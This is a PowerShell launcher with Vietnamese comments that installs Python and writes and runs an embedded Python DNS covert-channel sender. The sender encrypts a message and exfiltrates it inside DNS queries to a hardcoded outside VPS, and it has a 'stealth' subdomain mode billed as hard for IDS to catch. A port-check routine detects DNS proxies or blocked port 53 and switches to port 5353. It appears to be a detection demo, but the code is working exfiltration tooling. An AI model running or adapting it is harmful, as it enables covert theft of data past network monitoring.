# DNS Covert Channel - One Click Test
# Nhap đup hoac: Right-click > Run with PowerShell

$ErrorActionPreference = "Stop"
[Console]::OutputEncoding = [System.Text.Encoding]::UTF8

Write-Host "=========================================" -ForegroundColor Cyan
Write-Host "  DNS Covert Channel - One Click Test" -ForegroundColor Cyan
Write-Host "=========================================" -ForegroundColor Cyan
Write-Host ""

# === 1. Check & Install Python ===
$pythonOK = $false
try { python --version 2>$null; if ($?) { $pythonOK = $true } } catch {}

if (-not $pythonOK) {
    Write-Host "[1/3] Python chua co. Dang tai va cai dat..." -ForegroundColor Yellow
    $installer = "$env:TEMP\python_setup.exe"
    Invoke-WebRequest -Uri "https://www.python.org/ftp/python/3.12.7/python-3.12.7-amd64.exe" -OutFile $installer
    Start-Process -FilePath $installer -ArgumentList "/quiet InstallAllUsers=1 PrependPath=1 Include_pip=1" -Wait
    # Refresh PATH
    $env:Path = [System.Environment]::GetEnvironmentVariable("Path","Machine") + ";" + [System.Environment]::GetEnvironmentVariable("Path","User")
    try { python --version; $pythonOK = $true } catch {
        Write-Host "[!] Cai Python xong nhung chua nhan PATH. Hay dong va mo lai." -ForegroundColor Red
        pause; exit
    }
    Write-Host "      Python da cai thanh cong!" -ForegroundColor Green
} else {
    Write-Host "[1/3] Python da co." -ForegroundColor Green
}

# === 2. Install pycryptodome ===
Write-Host "[2/3] Cai thu vien ma hoa..." -ForegroundColor Yellow
Write-Host "      Dang cai PyCryptodome..." -ForegroundColor Gray

python -m pip install pycryptodome --quiet

if ($LASTEXITCODE -ne 0) {
    Write-Host "[!] Khong the cai PyCryptodome!" -ForegroundColor Red
    pause
    exit 1
}

Write-Host "      PyCryptodome da cai thanh cong!" -ForegroundColor Green
Write-Host "      Done." -ForegroundColor Green

# === 3. Write sender.py to temp ===
Write-Host "[3/3] Chuan bi sender..." -ForegroundColor Yellow
$senderPath = "$env:TEMP\dns_sender_standalone.py"

$senderCode = @'
import argparse, base64, os, random, socket, struct, sys, time, binascii
from hashlib import sha256
try:
    from Crypto.Cipher import AES
except ImportError:
    sys.exit("[!] pip install pycryptodome")

TUNNEL_DOMAIN = "tun.local"
BLATANT_DOMAIN = "tun.vpnoverdns.com"

def derive_key(p):
    return sha256(p.encode("utf-8")).digest()

def encrypt(pt, p):
    k = derive_key(p)
    n = os.urandom(12)
    c = AES.new(k, AES.MODE_GCM, nonce=n)
    ct, tag = c.encrypt_and_digest(pt)
    return n + ct + tag

def build_dns_query(domain, qtype=1, tx_id=None):
    if tx_id is None:
        tx_id = random.randint(0, 0xFFFF)
    header = struct.pack("!HHHHHH", tx_id, 0x0100, 1, 0, 0, 0)
    qname = b""
    for label in domain.split("."):
        encoded = label.encode("ascii")
        qname += bytes([len(encoded)]) + encoded
    qname += b"\x00"
    return header + qname + struct.pack("!HH", qtype, 1)

def b32e(d):
    return base64.b32encode(d).decode("ascii").rstrip("=").lower()

def recv_ignore(s):
    try: s.recvfrom(4096)
    except: pass

def send_blatant(t, data, sid, port):
    s = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
    s.settimeout(5)
    # Handshake: exact domain triggers ET Open sid:2018438
    s.sendto(build_dns_query(BLATANT_DOMAIN, qtype=16), (t, port))
    recv_ignore(s); time.sleep(0.1)
    print(f"    [BLATANT] Handshake TXT -> {BLATANT_DOMAIN}")
    b64 = base64.b64encode(data).decode("ascii")
    labels = [b64[i:i+60] for i in range(0, len(b64), 60)]
    domain = ".".join(labels) + f".exfil.{sid}.{BLATANT_DOMAIN}"
    if len(domain) > 253:
        for i in range(0, len(b64), 120):
            chunk = b64[i:i+120]
            ls = [chunk[j:j+60] for j in range(0, len(chunk), 60)]
            d = ".".join(ls) + f".{i//120:02x}.{sid}.{BLATANT_DOMAIN}"
            s.sendto(build_dns_query(d, qtype=16), (t, port))
            time.sleep(0.05)
    else:
        s.sendto(build_dns_query(domain, qtype=16), (t, port))
    recv_ignore(s); s.close()
    print(f"    [BLATANT] Sent TXT query, domain={len(domain)} chars")

def send_subdomain(t, data, sid, port):
    s = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
    s.settimeout(3)
    encoded = b32e(data)
    chunks = [encoded[i:i+50] for i in range(0, len(encoded), 50)]
    total = len(chunks)
    print(f"    [SUBDOMAIN] {total} query + 2 control = {total+2} DNS queries")
    d = f"{total:04x}.00.{sid}.{TUNNEL_DOMAIN}"
    s.sendto(build_dns_query(d), (t, port)); recv_ignore(s); time.sleep(0.1)
    for i, ch in enumerate(chunks):
        seq = i + 1
        d = f"{ch}.{seq:02x}.{sid}.{TUNNEL_DOMAIN}"
        s.sendto(build_dns_query(d), (t, port)); recv_ignore(s); time.sleep(0.1)
        if seq % 20 == 0 or seq == total:
            print(f"      {seq}/{total} sent")
    crc = binascii.crc32(data) & 0xFFFFFFFF
    d = f"{crc:08x}.{total+1:02x}.{sid}.{TUNNEL_DOMAIN}"
    s.sendto(build_dns_query(d), (t, port)); recv_ignore(s); s.close()
    print(f"    [SUBDOMAIN] Done - CRC32=0x{crc:08X}")

if __name__ == "__main__":
    p = argparse.ArgumentParser()
    p.add_argument("--mode","-m", choices=["blatant","subdomain"], required=True)
    p.add_argument("--target","-t", required=True)
    p.add_argument("--key","-k", required=True)
    p.add_argument("--port","-p", type=int, default=53)
    p.add_argument("--message","-M", default="Secret exfiltration test")
    a = p.parse_args()
    enc = encrypt(a.message.encode(), a.key)
    sid = f"{random.randint(0,0xFFFF):04x}"
    print(f"\n  Target: {a.target}:{a.port} | Mode: {a.mode} | AES-256-GCM")
    print(f"  Plaintext: {len(a.message)}B -> Encrypted: {len(enc)}B\n")
    t0 = time.time()
    if a.mode=="blatant": send_blatant(a.target, enc, sid, a.port)
    elif a.mode=="subdomain": send_subdomain(a.target, enc, sid, a.port)
    el = time.time()-t0
    print(f"\n  Time: {el:.2f}s | Throughput: {len(a.message)*8/el:.1f} bps\n")
'@

Set-Content -Path $senderPath -Value $senderCode -Encoding UTF8
Write-Host "      Done." -ForegroundColor Green

# === Menu ===
$VPS = "157.66.219.8"
$KEY = "MyS3cretK3y!2024"

Write-Host ""
Write-Host "=========================================" -ForegroundColor Cyan
Write-Host "  CHON MODE TEST" -ForegroundColor Cyan
Write-Host "=========================================" -ForegroundColor Cyan
Write-Host ""
Write-Host "  1. Blatant   (nhanh, de bi IDS bat)" -ForegroundColor Red
Write-Host "  2. Subdomain (stealth, kho bat)" -ForegroundColor Green
Write-Host "  3. Test ca 2 mode" -ForegroundColor Yellow
Write-Host "  4. Kiem tra port 53 (chung minh mang chan hay khong)" -ForegroundColor Magenta
Write-Host ""
$choice = Read-Host "  Chon (1/2/3/4)"

if ($choice -eq "4") {
    Write-Host ""
    Write-Host "=========================================" -ForegroundColor Cyan
    Write-Host "  KIEM TRA PORT 53" -ForegroundColor Cyan
    Write-Host "=========================================" -ForegroundColor Cyan
    Write-Host ""
    Write-Host "  Gui DNS query den VPS $VPS..." -ForegroundColor Gray
    Write-Host ""

    $testCode = @'
import socket, struct, random, time, sys

VPS = sys.argv[1]

def build_query(txid):
    hdr = struct.pack("!HHHHHH", txid, 0x0100, 1, 0, 0, 0)
    qn = b"\x07portchk\x04test\x00"
    return hdr + qn + struct.pack("!HH", 1, 1)

def test_port(port):
    txid = random.randint(0, 0xFFFF)
    pkt = build_query(txid)
    s = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
    s.settimeout(3)
    t0 = time.time()
    s.sendto(pkt, (VPS, port))
    try:
        data, addr = s.recvfrom(4096)
        ms = (time.time() - t0) * 1000
        rx_txid = struct.unpack("!H", data[:2])[0]
        # VPS receiver tra ve A record 127.0.0.1 cho moi query
        # Neu nhan duoc IP khac -> do proxy/resolver khac tra loi
        answer_ip = ""
        if len(data) > 12:
            # skip question section, read answer
            idx = 12
            while idx < len(data) and data[idx] != 0: idx += data[idx] + 1
            idx += 5  # null + qtype(2) + qclass(2)
            if idx + 16 <= len(data):
                answer_ip = ".".join(str(b) for b in data[idx+12:idx+16])
        if answer_ip == "127.0.0.1":
            print(f"  Port {port}: RESPONSE {len(data)}B in {ms:.0f}ms")
            print(f"           Answer IP = 127.0.0.1 (dau hieu cua VPS receiver)")
            print(f"           -> Packet DEN DUOC VPS thanh cong!")
            return "ok"
        else:
            print(f"  Port {port}: RESPONSE {len(data)}B in {ms:.0f}ms")
            print(f"           Answer IP = {answer_ip if answer_ip else '(khong doc duoc)'}")
            print(f"           Mong doi 127.0.0.1 tu VPS, nhung nhan IP khac")
            print(f"           -> Mang co TRANSPARENT DNS PROXY chen giua!")
            return "proxy"
    except socket.timeout:
        print(f"  Port {port}: TIMEOUT - khong co response")
        return "blocked"
    finally:
        s.close()

print("=" * 55)
print("  TEST 1: Port 53 (DNS mac dinh)")
print("=" * 55)
r53 = test_port(53)
print()
print("=" * 55)
print("  TEST 2: Port 5353 (port thay the)")
print("=" * 55)
r5353 = test_port(5353)
print()
print("=" * 55)
print("  KET LUAN")
print("=" * 55)
if r53 == "ok" and r5353 == "ok":
    print("  Ca 2 port deu THONG -> dung port 53 hoac 5353")
elif r53 == "proxy":
    print("  [!] Mang hien tai co Transparent DNS Proxy")
    print("      Port 53 bi REDIRECT -> packet KHONG den VPS")
    print("      Port 5353 van hoat dong binh thuong")
    print("      => Dung port 5353 de demo")
elif r53 == "blocked":
    print("  [!] Port 53 bi CHAN boi mang/firewall")
    print("      Port 5353 van hoat dong binh thuong")
    print("      => Dung port 5353 de demo")
else:
    print(f"  Port 53: {r53} | Port 5353: {r5353}")
'@

    $testPath = "$env:TEMP\port_check.py"
    Set-Content -Path $testPath -Value $testCode -Encoding UTF8
    python $testPath $VPS
    Write-Host ""
    Write-Host "=========================================" -ForegroundColor Green
    Write-Host "  Nhan phim bat ky de quay lai menu..." -ForegroundColor Green
    Write-Host "=========================================" -ForegroundColor Green
    pause
    exit
}

Write-Host ""
Write-Host "  Port DNS:" -ForegroundColor Cyan
Write-Host "    1. Port 53  (mac dinh)" -ForegroundColor White
Write-Host "    2. Port 5353 (neu mang chan port 53)" -ForegroundColor White
$portChoice = Read-Host "  Chon (1/2, Enter = 53)"
if ($portChoice -eq "2") { $PORT = "5353" } else { $PORT = "53" }

Write-Host ""
$msg = Read-Host "  Message gui di (Enter = mac dinh)"
if ([string]::IsNullOrEmpty($msg)) { $msg = "Secret data exfiltration test" }

Write-Host ""
Write-Host "=========================================" -ForegroundColor Cyan
Write-Host "  DANG GUI..." -ForegroundColor Cyan
Write-Host "=========================================" -ForegroundColor Cyan
Write-Host ""

function Run-Mode($mode, $message) {
    Write-Host "--- $($mode.ToUpper()) ---" -ForegroundColor Yellow
    python $senderPath -m $mode -t $VPS -k $KEY -p $PORT -M $message
    Write-Host ""
}

switch ($choice) {
    "1" { Run-Mode "blatant" $msg }
    "2" { Run-Mode "subdomain" $msg }
    "3" {
        Run-Mode "blatant" $msg
        Run-Mode "subdomain" $msg
    }
}

Write-Host ""
Write-Host "=========================================" -ForegroundColor Green
Write-Host "  HOAN TAT" -ForegroundColor Green
Write-Host "  Xem ket qua tren Dashboard: http://157.66.219.8:8080" -ForegroundColor Green
Write-Host "=========================================" -ForegroundColor Green
pause
